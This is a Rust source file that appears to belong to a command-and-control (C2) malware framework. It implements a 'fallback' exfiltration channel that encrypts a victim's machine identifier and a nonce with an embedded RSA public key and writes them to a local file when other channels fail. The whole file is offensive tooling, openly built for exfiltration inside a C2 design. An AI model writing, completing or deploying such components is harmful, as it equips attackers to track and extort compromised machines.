use std::path::PathBuf;

use crate::c2::c2_manager::{Channel, ChannelError, ExfilPayload};
use crate::Helper;

pub struct Fallback {
    pub path: PathBuf,
    pub public_key: &'static str,
}

impl Fallback {
    pub fn new(path: PathBuf, public_key: &'static str) -> Self {
        Fallback { path, public_key }
    }

    pub fn save_file(&self, p: &ExfilPayload) -> Result<(), ChannelError> {
        let file = match Helper::files_io::fallback_file() {
            Some(p) => p,
            None => return Err(ChannelError::InvalidConfig),
        };

        if let Some(parent) = file.parent() {
            std::fs::create_dir_all(parent).map_err(|_| ChannelError::Other)?;
        }

        let plaintext = format!("{}:{}", p.machine_identifier, p.nonce_hex);
        let wrapped = Helper::rsa::wrap(plaintext.as_bytes(), self.public_key).map_err(|_| ChannelError::Other)?;

        std::fs::write(&file, wrapped).map_err(|_| ChannelError::Other)
    }
}

impl Channel for Fallback {
    fn name(&self) -> &'static str { "fallback" }

    fn validate(&self) -> Result<(), ChannelError> {
        if self.path.as_os_str().is_empty() { return Err(ChannelError::InvalidConfig); }
        if !self.path.is_absolute() { return Err(ChannelError::InvalidConfig); }
        if self.path.file_name().is_none() { return Err(ChannelError::InvalidConfig); }
        Ok(())
    }

    fn send(&self, p: &ExfilPayload) -> Result<(), ChannelError> {
        self.save_file(p)
    }

    fn destroy(&mut self) {}
}